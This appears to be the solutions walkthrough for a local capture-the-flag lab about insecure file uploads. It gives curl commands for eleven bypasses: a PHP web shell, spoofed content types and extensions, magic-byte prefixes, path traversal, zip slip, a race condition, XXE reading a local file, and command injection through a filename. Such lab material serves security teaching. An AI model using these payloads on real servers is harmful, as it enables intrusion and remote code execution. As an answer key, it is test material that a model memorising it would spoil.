# Solutions · File upload (Stopbath)

Spoilers. Flags are random for every new container, so this file shows how each key is read.
`tests/solve.py` does the same over HTTP.

App: `http://127.0.0.1:8280`

```bash
cd "$(mktemp -d)"
B=http://127.0.0.1:8280
printf '<?php system($_GET[0]); ?>' > shell.php
run() { curl -s -G "$B/$1/files/$2" --data-urlencode "0=${3:-cat key-*.txt}"; echo; }
```

The files to upload are written to a scratch folder. `run TRAY FILE [COMMAND]` asks for a file you
uploaded to a tray and gives it a command to run. Without a command it prints the key.

| # | Tray | What it checks | What gets through |
|---|------|----------------|-------------------|
| 1 | Front counter | the extension, in the browser | any request not made by the page |
| 2 | Proof sheets | the `Content-Type` of the part | `type=image/png` |
| 3 | Print orders | a list of banned extensions | `.phtml` (or `.phar`) |
| 4 | Negatives | the name contains a picture's extension | `shell.jpg.php` |
| 5 | Flatbed scans | the first bytes | `GIF89a` in front of the code |
| 6 | Retouching | removes `.php`, `.phtml`, `.phar` once | `shell.p.phphp` |
| 7 | Album inbox | nothing: the inbox never runs anything | `save_as=../shell.php` |
| 8 | Drying line | name and first bytes, after keeping the file | asking for it before it is deleted |
| 9 | Contact sheets | a zip, unpacked where nothing runs | an entry called `../../shell.php` |
| 10 | Frames | `.svg` only, parsed as XML | an external entity |
| 11 | Labels | extension, first bytes, a still folder | the file name, in a command line |

---

## 1 · Front counter

```bash
curl -s -o /dev/null -F 'file=@shell.php' $B/counter
run counter shell.php
```

The only check is the script on the page. The server keeps whatever it is sent.

## 2 · Proof sheets

```bash
curl -s -o /dev/null -F 'file=@shell.php;type=image/png' $B/proofs
run proofs shell.php
```

## 3 · Print orders

```bash
curl -s -o /dev/null -F 'file=@shell.php;filename=shell.phtml' $B/prints
run prints shell.phtml
```

The list bans `php`, `php3`, `php4`, `php5`, `php7`, `pht`, `phps` and a few scripts, in any
case. The web server runs `.php`, `.phtml` and `.phar`.

## 4 · Negatives

```bash
curl -s -o /dev/null -F 'file=@shell.php;filename=shell.jpg.php' $B/negatives
run negatives shell.jpg.php
```

`preg_match('/\.(jpe?g|png|gif)/i', $name)` has no `$` at the end: it is happy to find the
extension in the middle.

## 5 · Flatbed scans

```bash
printf 'GIF89a<?php system($_GET[0]); ?>' > scan.php
curl -s -o /dev/null -F 'file=@scan.php' $B/scans
run scans scan.php
```

## 6 · Retouching

```bash
curl -s -o /dev/null -F 'file=@shell.php;filename=shell.p.phphp' $B/retouch
run retouch shell.php
```

`str_ireplace('.php', '', 'shell.p.phphp')` takes out the `.php` in the middle and leaves
`shell.php`. The replacement is not run again on its own result.

## 7 · Album inbox

```bash
curl -s -o /dev/null -F 'file=@shell.php' -F 'save_as=../shell.php' $B/albums
run albums shell.php
```

The destination is `'files/inbox/' . $save_as`. One `../` puts the file in `files/`, where the
usual rule applies.

## 8 · Drying line

```bash
curl -s -o /dev/null -F 'file=@shell.php' $B/drying &
for i in $(seq 30); do run drying shell.php | grep -o 'FLAG{[^}]*}' && break; sleep 0.1; done; wait
```

The file is moved to `files/` first, the scanner takes a second and a half, and only then is
the file deleted. A `.php` that starts like a GIF is deleted too: the scanner checks the name
as well.

## 9 · Contact sheets

```bash
python3 -c "import zipfile; z=zipfile.ZipFile('sheet.zip','w'); z.writestr('../../shell.php', open('shell.php').read()); z.close()"
curl -s -o /dev/null -F 'file=@sheet.zip' $B/contact
run contact shell.php
```

Every entry is written to `files/sheets/<number>/` plus its name. Two `../` leave the sheet's
folder and the sheets folder.

## 10 · Frames

```bash
cat > frame.svg <<'XML'
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY key SYSTEM "file:///srv/stopbath/frames/secret.txt">]>
<svg xmlns="http://www.w3.org/2000/svg" width="40" height="30"><title>&key;</title></svg>
XML
curl -s -F 'file=@frame.svg' $B/frames | grep -o 'FLAG{[^}]*}'
```

The drawing is loaded with `LIBXML_NOENT`, which replaces entities, and the title goes on the
shelf label.

## 11 · Labels

```bash
printf 'GIF89a' > print.gif
curl -s -F 'file=@print.gif;filename="x;cat key-*.txt;#.jpg"' $B/labels | grep -o 'FLAG{[^}]*}'
```

The label is the output of `sha1sum files/prints/NAME`, built as text. The name ends in
`.jpg`, the file starts like a GIF, and the shell reads the name as three things: a checksum
of a file that does not exist, your command, and a comment.
